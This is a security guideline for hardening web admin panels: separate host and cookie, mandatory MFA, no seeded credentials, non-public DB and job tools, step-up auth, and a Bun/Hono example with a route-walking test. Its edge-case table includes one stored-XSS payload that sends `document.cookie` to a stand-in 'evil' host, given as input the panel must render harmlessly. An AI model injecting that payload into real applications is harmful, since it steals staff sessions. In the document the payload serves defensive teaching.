# Admin panel hardening

- **Situation:** the store, clinic or school back office ("لوحة التحكم", "/admin"), the first admin account, "admin/admin123" seeded in production, admin URL found by bots, job dashboards or DB tools left public, staff leaving the company, admins viewing customer-written content, a pentest of the dashboard.
- **Skip when:** there is no privileged UI (all admin work is SQL through a reviewed runbook). The actions of our own SaaS staff console (reasons, approvals, tenant context): `domains/saas/admin-console.md`; roles and permissions: `backend/auth/rbac.md`.
- **Decision:** the admin panel is a separate surface (own host, own cookie, own middleware chain) where every route checks a staff session with MFA and a permission on the server, hiding the UI is never the protection; there are no default or seeded credentials, the first admin is created from the server shell, and every tool that is not the panel itself (job boards, DB consoles, API docs, debug routes) is unreachable from the internet. Hostnames, timeouts and role names are defaults when the project has none; server-side checks, MFA for admins and no default credentials stay absolute.

## Levels

| Level | Pick when |
|---|---|
| Minimum | Any admin UI: server-side checks on every route, MFA, no default credentials, tools not public |
| Standard | Production: separate host and cookie, strict CSP, step-up for dangerous actions, audit, offboarding |
| Advanced | Money or sensitive data: IP allowlist or identity-aware proxy, hardware keys, two-person approval |

## Rules

### Minimum — always, never cut

- Every admin API route sits behind one middleware chain: staff session → MFA satisfied → permission for this action (`backend/auth/rbac.md`). A route added later without the chain fails a test that walks the router.
- Customer sessions are rejected on admin routes with `401`; admin APIs never trust a role or flag sent by the client.
- No seeded admin in any environment except local: no `admin@example.com` / `admin123`, no `/setup` page that creates the first admin. The first admin is created by a CLI command on the server, which prints a one-time set-password link valid 30 minutes.
- MFA (TOTP or WebAuthn) is mandatory for every admin before any admin route answers; an admin without MFA can only reach the MFA enrolment route.
- Not public, ever: pg-boss or Bull dashboards, Adminer, pgAdmin, phpMyAdmin, Swagger UI with live credentials, `/debug`, `/metrics`, framework dev tools. They listen on `127.0.0.1` and are reached through an SSH tunnel, or sit behind the same staff chain.
- Customer-written content shown in the admin (names, notes, reviews, file names, support messages) goes through the same escaping and sanitising as anywhere (`security/xss-user-content.md`); admin screens are the prime target of stored XSS. Exports to Excel follow `security/csv-formula-injection.md`.
- Admin sign-in has its own lockout and rate limits (`security/brute-force-lockout.md`), with the same `401 AUTH_INVALID` for unknown and wrong credentials.

### Standard — adds

- Separate host (`admin.example.com`) with its own host-only cookie (`__Host-AdminSession`), so a customer-side XSS cannot ride the admin session and vice versa (`security/session-hijack-fixation.md`).
- Strict CSP on the admin host (no inline scripts, `frame-ancestors 'none'`), stricter than the storefront (`security/headers-cors-csrf.md`).
- Staff sessions: 30 minutes idle, 12 hours absolute; removing or disabling a staff member revokes every session at once.
- Dangerous actions (refund, delete, export customers, change roles, change payout settings) need step-up (`RequireRecentAuth`, default 5 minutes and 2 factors, `403 STEP_UP_REQUIRED`, `backend/auth/step-up-auth.md`) and write an audit row with before and after (`backend/data/audit-log.md`).
- `robots.txt` and an unguessable path are not security; they only cut bot noise. The real checks stay.

### Advanced — adds

- Admin host reachable only through an IP allowlist from `SystemSettings`, a VPN or an identity-aware proxy (Cloudflare Access); the allowlist is edited from the server shell, so an admin cannot lock everyone out from the UI.
- WebAuthn security keys for owners and finance roles; two-person approval for the most dangerous actions (`backend/workflows/approvals.md`).
- Quarterly review of staff accounts, roles and last use.

## Edge cases

| Case | Expected behaviour |
|---|---|
| Bot requests `/admin`, `/wp-admin`, `/phpmyadmin`, `/adminer.php` on the storefront host | `404`; the admin is on its own host, DB tools are not served at all |
| Customer session cookie sent to `admin.example.com/api/orders` | `401`; customer cookies are host-only to the storefront and never accepted by the admin chain |
| Staff member signed in, no MFA enrolled yet | Every admin route except MFA enrolment returns `403 MFA_REQUIRED` |
| Customer sets their name to `<img src=x onerror=fetch('//evil/'+document.cookie)>` and an admin opens the order | Rendered as text; CSP blocks inline handlers anyway; the admin cookie is `HttpOnly` |
| New route `/admin/api/reports/salaries` merged without the middleware | The router test that lists every admin route without the chain fails in CI |
| Fresh production deploy | No admin exists; `bun run admin:create --email …` on the server prints a one-time link; the public site has no setup page |
| Staff member leaves; their laptop is still signed in | Disabling the account revokes all chains; the next request is `401` |
| Admin of tenant A edits a URL to tenant B's customer id | `404 CUSTOMER_NOT_FOUND`; admin queries carry the tenant filter like any other |
| Owner loses phone with the authenticator | Recovery codes (hashed, single-use), or another owner resets MFA with an audit row, or the waiting-period flow of `backend/auth/account-recovery.md`; never by email alone |
| Admin with a 3-hour-old session issues a refund | `403 STEP_UP_REQUIRED`; after the password and 2FA code the refund proceeds |
| Data at 100×: 200 staff, 50M orders, admin search used all day | Admin lists are paginated (max 100 per page), search needs 2+ characters on indexed columns; no export without a job |
| Twice / parallel: two admins delete the same product at once | Conditional update on `IsDeleted = false`: one succeeds, the other gets `404`; one audit row |

## Example — Standard, Bun + Hono

```ts
export const AdminApp = new Hono<AdminEnv>()

AdminApp.use("*", async (C, Next) => {
  if (new URL(C.req.url).hostname !== GetSetting("Admin.Host")) throw new AppError("NOT_FOUND", 404)
  await Next()
})
AdminApp.use("*", RequireStaffSession("__Host-AdminSession"))
AdminApp.use("*", async (C, Next) => {
  const Path = new URL(C.req.url).pathname
  if (!C.get("Staff").MfaVerified && !Path.startsWith("/admin/api/mfa/")) throw new AppError("MFA_REQUIRED", 403)
  await Next()
})

AdminApp.post("/admin/api/refunds", RequirePermission("Refunds.Create"), RequireRecentAuth({ MaxAgeSeconds: 300, Factors: 2 }), zValidator("json", RefundInput), CreateRefund)
AdminApp.get("/admin/api/customers", RequirePermission("Customers.Read"), zValidator("query", CustomerListQuery), ListCustomers)
```

```ts
test("every admin route declares a permission", () => {
  const Routes = AdminApp.routes.filter((R) => R.method !== "ALL")
  const Guarded = new Set(Routes.filter((R) => IsPermissionMiddleware(R.handler)).map((R) => `${R.method} ${R.path}`))
  const Missing = [...new Set(Routes.map((R) => `${R.method} ${R.path}`))].filter((Key) => !Guarded.has(Key))
  expect(Missing).toEqual([])
})
```

`RequireStaffSession` reads only the admin cookie and loads a staff identity (never a customer); `RequireRecentAuth` is the step-up middleware from `backend/auth/step-up-auth.md`. Hono lists each handler of a route as its own entry in `routes` and `use("*")` middleware as method `ALL` (checked on Hono 4.13), so the test groups by method and path; `IsPermissionMiddleware` checks a marker that `RequirePermission` sets on the function it returns. Keep the test even if the marker mechanism differs.

Other stacks: Laravel puts admin routes in their own route group with `auth:admin` guard and middleware; Django admin needs `django-otp` (or similar) for MFA and a non-default URL; Next.js admin pages check the session in the server action or route handler, not in `middleware.ts` alone.

## Verify

- [ ] `[M]` The route-walking test passes; removing the permission from one route makes it fail.
- [ ] `[M]` `grep -rnE "admin123|password: ['\"]admin" src/ seeds/` finds nothing outside local seeds.
- [ ] `[M]` From the internet, the job dashboard and DB tool ports and paths do not answer.
- [ ] `[M]` An admin without MFA gets 403 on every route except enrolment.
- [ ] `[S]` A customer cookie is never sent to the admin host (browser devtools); disabling a staff member ends their session on the next request.
- [ ] `[A]` The admin host refuses connections from an IP outside the allowlist.

## Pitfalls

- **Hiding admin buttons in the React app** → the API still accepts the call → permission check on the server route.
- **A shared cookie for storefront and admin on `.example.com`** → one XSS on the storefront becomes an admin takeover → separate hosts and host-only cookies.
- **Bull or pg-boss dashboard mounted at `/jobs` without auth** → anyone can read payloads and retry jobs → localhost plus tunnel, or the staff chain.

## Related

`domains/saas/admin-console.md` · `backend/auth/rbac.md` · `backend/auth/impersonation.md` · `security/session-hijack-fixation.md` · `security/xss-user-content.md` · `security/headers-cors-csrf.md` · `devops/nginx-tls.md`
